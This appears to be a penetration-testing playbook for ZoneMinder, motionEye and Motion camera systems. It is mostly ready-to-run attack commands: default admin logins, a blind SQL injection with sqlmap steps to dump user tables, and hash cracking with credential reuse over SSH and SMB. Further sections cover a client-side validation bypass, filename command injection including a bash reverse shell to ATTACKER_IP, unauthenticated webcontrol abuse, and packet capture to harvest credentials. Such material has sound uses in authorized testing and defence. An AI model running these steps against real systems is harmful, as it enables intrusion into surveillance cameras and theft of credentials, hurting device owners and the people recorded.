# CCTV / NVR Web Stack Field Playbook

Scope: ZoneMinder, motionEye, and Motion (motion daemon) web interfaces and adjacent video services. All actions assume an authorized engagement, a documented scope, and operator-held access where stated.

## Target Fingerprinting

**When to use:** Initial recon of any host that appears to run a CCTV/NVR stack, or when a port scan surfaces unknown HTTP services on high ports.

Actions:

1. Probe the canonical path prefixes and loopback service ports.
2. Record every service that answers, including loopback-only ones (these become post-foothold targets).
3. Note the exposed version banner — it selects the applicable vulnerability class.

| Indicator | Path / Port | Product |
|---|---|---|
| NVR web UI | `/zm/` | ZoneMinder |
| Camera web UI | `127.0.0.1:8765` | motionEye |
| Motion webcontrol | `127.0.0.1:7999` | Motion |
| RTSP | `8554` | streaming side service |
| RTMP | `1935` | streaming side service |

```bash
for p in 80 443 8080 8765 7999 8554 1935; do
  printf '%s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' --max-time 3 "http://127.0.0.1:$p/"
done
```

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/zm/
curl -s -I http://127.0.0.1:8765/
curl -s -I http://127.0.0.1:7999/
```

4. If host access exists, read configuration first — it maps DB credentials, auth model, and product versions.

```bash
cat /etc/motioneye/motioneye.conf
ls -la /etc/motioneye/
ls /etc/zm/ 2>/dev/null
```

## ZoneMinder Default Credential Check

**When to use:** Any ZoneMinder instance whose version banner or UI is exposed. Default admin login yields full camera control and database access without any exploit chain.

Preconditions: unauthenticated HTTP access to `/zm/`.

Actions:

1. Try the documented default pair.
2. Compare the returned page for a logged-in vs. login form state.
3. Enumerate the version from the UI footer or `index.php` output, then map it to local source or package version.

```bash
curl -s -i -X POST http://TARGET/zm/index.php \
  -d 'action=login&username=admin&password=admin'
```

```bash
curl -s http://TARGET/zm/ | grep -iE 'version|ZoneMinder' | head -20
```

4. With a valid session, dump the config view to identify DB name, tables, and the auth model.

## ZoneMinder Blind SQLi in `action=removetag`

**When to use:** ZoneMinder version **1.37.x ≤ 1.37.64** (unpatched). The `tid` parameter reaches an unsanitized concatenation into a raw SQL string, giving blind injection with a working Boolean oracle.

Preconditions: unauthenticated access to `/zm/index.php`; affected version confirmed; a request file captured.

Vulnerable sink:

```
$sql = "SELECT * FROM Events_Tags WHERE TagId = $tagId";
```

Actions:

1. Confirm the endpoint responds and capture the baseline request.

```bash
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' \
  "http://TARGET/zm/index.php?view=request&request=event&action=removetag&tid=1"
```

2. Prove injection with a time-based payload.

```bash
curl -s -o /dev/null -w '%{time_total}\n' \
  "http://TARGET/zm/index.php?view=request&request=event&action=removetag&tid=1%20AND%20SLEEP(5)"
```

3. Establish the faster Boolean oracle — append a true condition (HTTP 200) and a false condition (different response), and measure which signal is cleaner.

```
1 AND 1=1
1 AND 1=2
```

4. Determine the UNION column count for the target query.

```
1 UNION SELECT 1,2,3,4
```

5. Hand the confirmed shape to sqlmap with the Boolean technique and explicit prefix, so extraction does not fall back to slow time-based mode. A working shape with 4 columns and HTTP 200 meaning True:

```
sqlmap -r removetag.request -p tid --batch \
--prefix="1 UNION SELECT 1,2,3,4 WHERE " \
--code 200 --technique=B --flush-session
```

6. Enumerate only the tables of interest.

```
sqlmap -r removetag.request -p tid --batch \
--prefix="1 UNION SELECT 1,2,3,4 WHERE " \
--code 200 --technique=B \
-D zm -T Users -C Username,Password,Name,Email --dump
```

## ZoneMinder Credential Reuse

**When to use:** Immediately after a successful `Users` table dump.

Preconditions: extracted hash values; cracking wordlist available (e.g. `/opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`).

Actions:

1. Identify the hash algorithm before cracking — `$2y$`/`$2b$` means bcrypt (mode `3200`).
2. Crack only the dumped application users.
3. Replay the recovered password against operator-facing services: SSH, `su`, SMB, VPN.

```
hashcat zm.hashes /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt --user -m 3200
```

4. Test reuse.

```bash
ssh -o StrictHostKeyChecking=no user@TARGET -p 22
smbclient -L //TARGET -U user
```

## motionEye Client-Side Validation Bypass

**When to use:** motionEye admin UI rejects a field value (blocks characters like `$`) but the backend stores it unchanged. motionEye signs config requests with `_signature`, so a hand-edited JSON body is rejected — the signature must come from the browser.

Preconditions: valid motionEye admin session (or an alternative signature source); browser DevTools available.

Actions:

1. Perform the change through the legitimate UI so the browser computes a valid `_signature`.
2. Before submitting, neutralize the client-side validator in the console.

```
configUiValid = function() { return true; };
```

3. Submit the modified value through the normal UI workflow.
4. Confirm server-side persistence by reading the config back.

```bash
grep -E 'image_file_name|picture_filename|on_picture_save' /etc/motioneye/motioneye.conf
```

5. Treat this as a general pattern: motionEye validates, Motion parses and executes. Any motionEye-validated value is a candidate for a Motion-side injection.

## Motion Filename-to-Shell Injection

**When to use:** Any motionEye/Motion deployment where a filename field (`image_file_name`, `picture_filename`) is attacker-influenced and `on_picture_save` hooks interpolate `%f`. If the Motion process or hook runs as root, this is root RCE.

Preconditions: ability to set the filename field (via motionEye admin or an exposed webcontrol); a hook string containing `%f`.

Actions:

1. Confirm `%f` interpolation exists in the hook configuration.
2. Inject shell substitution into the filename value.
3. Trigger a picture save.
4. Verify execution.

Probe payloads:

```
$(id)
$(ping -c 1 ATTACKER_IP)
$(bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1')
```

5. Prefer a low-noise confirmation first (`$(id)`), then escalate to a reverse shell.

## Motion Unauthenticated Local Webcontrol

**When to use:** Motion webcontrol reachable on `127.0.0.1:7999` without authentication — typical once an attacker has host access, or when the service is bound to a routable interface. Advanced parameters (e.g. `webcontrol_parms 2`) may permit setting filename options even when `on_*` hooks are otherwise protected.

Preconditions: reachable webcontrol; `webcontrol_parms` set to a level allowing the target `config/set` keys.

Actions:

1. Probe the control interface and confirm unauthenticated access.

```bash
curl -s http://127.0.0.1:7999/
```

2. Read the current camera configuration.

```bash
curl -s "http://127.0.0.1:7999/1/config/list"
```

3. Set the output path, inject the payload filename, then trigger a capture.

```
curl -s "http://127.0.0.1:7999/1/config/set?picture_output=on"
curl -s "http://127.0.0.1:7999/1/config/set?picture_filename=%24(touch%20/tmp/pwned)"
curl -s "http://127.0.0.1:7999/1/config/set?emulate_motion=on"
```

4. Verify the file was created.

```bash
ls -la /tmp/pwned
```

Mechanism: the payload filename is used for the saved picture, that path is substituted into `on_picture_save` as `%f`, and the hook runs through a shell — so `$(...)` is expanded before the hook command runs.

## motionEye Stored SHA1 as Login Secret

**When to use:** You have read `@admin_password` from the motionEye config and are considering offline cracking. Many motionEye builds store the digest, not the plaintext — and the stored value may itself authenticate.

Preconditions: read access to `/etc/motioneye/motioneye.conf` or the equivalent.

Actions:

1. Read the value and identify the format.

```
@admin_password = sha1(real_password)
```

2. Compute a request signature using the stored hash-derived secret and attempt the admin UI login directly, before attempting any cracking.
3. Only crack if the digest-as-secret approach fails.

## Post-Foothold: Packet Capture via File Capabilities

**When to use:** A low-privilege shell on a Linux CCTV appliance where sudo is unavailable but the process inherits file capabilities. Capture loopback and container-bridge traffic to harvest cleartext internal credentials and undocumented management channels.

Preconditions: shell on the target; capture binary present.

Actions:

1. Enumerate capture-capable binaries and their capabilities.

```
getcap -r / 2>/dev/null
```

2. If `tcpdump` carries `cap_net_raw` (or `cap_net_admin,cap_net_raw`), capture traffic as the non-root user.

```
timeout 120 tcpdump -i any -w /tmp/capture.pcap
```

3. Review in Wireshark, prioritising: Conversations, Protocol Hierarchy, Follow TCP Stream on local and container management ports.

High-value conditions for this technique:

- Loopback or bridge services performing cleartext internal auth.
- Docker bridges exposing custom management channels.
- `/proc` mounted with `hidepid`, reducing normal process visibility — sniffing recovers the traffic instead.

4. Check for the hidepid condition and confirm the capture had privileges.

```bash
mount | grep -E 'proc|hidepid'
ls -lh /tmp/capture.pcap
```

## Post-Foothold: Local Credential Extraction

**When to use:** After obtaining a shell, before attempting any exploit — configuration files often contain reusable credentials.

Preconditions: shell access on the appliance.

Actions:

1. Collect motionEye configuration and any ZoneMinder config directory.
2. Extract credential-bearing lines.

```bash
grep -rEn '@admin_password|@motion_password|user|pass' /etc/motioneye/ 2>/dev/null
grep -rEn 'ZM_DC_(LOGIN|PASS)|ZM_AUTH' /etc/zm/ 2>/dev/null
```

3. Test each recovered credential against every reachable service (SSH, motionEye UI, Motion webcontrol, ZoneMinder UI).
4. Check for additional listening services that may accept the same secret.

```bash
ss -lntp 2>/dev/null || netstat -lntp
```

## Encrypted / Token-Protected Config Review

**When to use:** motionEye and Motion configuration files hold secrets in obfuscated or encrypted form (e.g. `*` prefixed or encrypted `motioneye` values) that block direct reuse.

Preconditions: read access to the config file and the corresponding product source.

Actions:

1. Identify the encrypted value prefix in the config.
2. Consult the product source for the corresponding decryption routine and the key derivation inputs.
3. Reproduce the decryption locally against the captured value rather than brute-forcing.

## Timing: Localhost Exposure After Host Access

**When to use:** A service that answered no requests during external recon but becomes reachable once you have a shell — common for motionEye (8765) and Motion webcontrol (7999) bound to loopback.

Preconditions: shell on the target.

Actions:

1. Compare external scan results against local listeners.
2. Pivot to the loopback-only services for post-foothold testing.
3. Use the local interface for everything described in the webcontrol sections — signature/validation logic is identical.

```bash
ss -lntp 2>/dev/null | grep -E '8765|7999'
curl -s http://127.0.0.1:8765/ | head -5
curl -s http://127.0.0.1:7999/ | head -5
```

## Version and Changelog Cross-Reference

**When to use:** Before selecting any exploit — to confirm the target is unpatched for the specific bug class, and to identify the closest vulnerable ancestor.

Preconditions: known product version.

Actions:

1. Map the runtime version to its upstream release.
2. Check the upstream changelog/security fixes for the affected component (ZoneMinder request handler; Motion config/hook handling; motionEye config API).
3. Only proceed with an exploit path when the changelog confirms no fix between the target version and the fix release.
4. Keep the product source tree locally — it is the ground truth for routes, DB access, and authentication behavior.

```bash
# local package/version discovery
dpkg -l | grep -Ei 'zoneminder|motion|motioneye'
rpm -qa | grep -Ei 'zoneminder|motion|motioneye'
```

## Evidence Handling

**When to use:** Throughout, to keep findings reproducible for the report.

Actions:

1. Save every HTTP request/response pair used for a proof to a file (e.g. `removetag.request` for sqlmap `-r`).
2. Record exact version strings, config snippets, and command output.
3. Clean up proof artifacts that could disrupt the device (delete files created by injection payloads once verified).

```bash
rm -f /tmp/pwned
```

## Quick Reference Table

| Product | Condition | Action | Outcome |
|---|---|---|---|
| ZoneMinder | any version | default credential `admin:admin` | full admin + DB access |
| ZoneMinder | 1.37.x ≤ 1.37.64 | `action=removetag` `tid` injection | blind SQLi → `Users` dump |
| ZoneMinder | dump obtained | hash type ID + crack + reuse | operator credential reuse |
| motionEye | client-side-only validation | neutralize `configUiValid` | backend accepts blocked characters |
| motionEye | `@admin_password` is `sha1(...)` | use digest as login secret | admin UI access without cracking |
| Motion | filename field + `%f` hook | `$(id)` in filename | command execution |
| Motion | webcontrol unauthenticated on 7999 | `config/set` + `emulate_motion` | command execution |
| Linux appliance | `tcpdump` has `cap_net_raw` | capture loopback/bridge traffic | cleartext internal credentials |
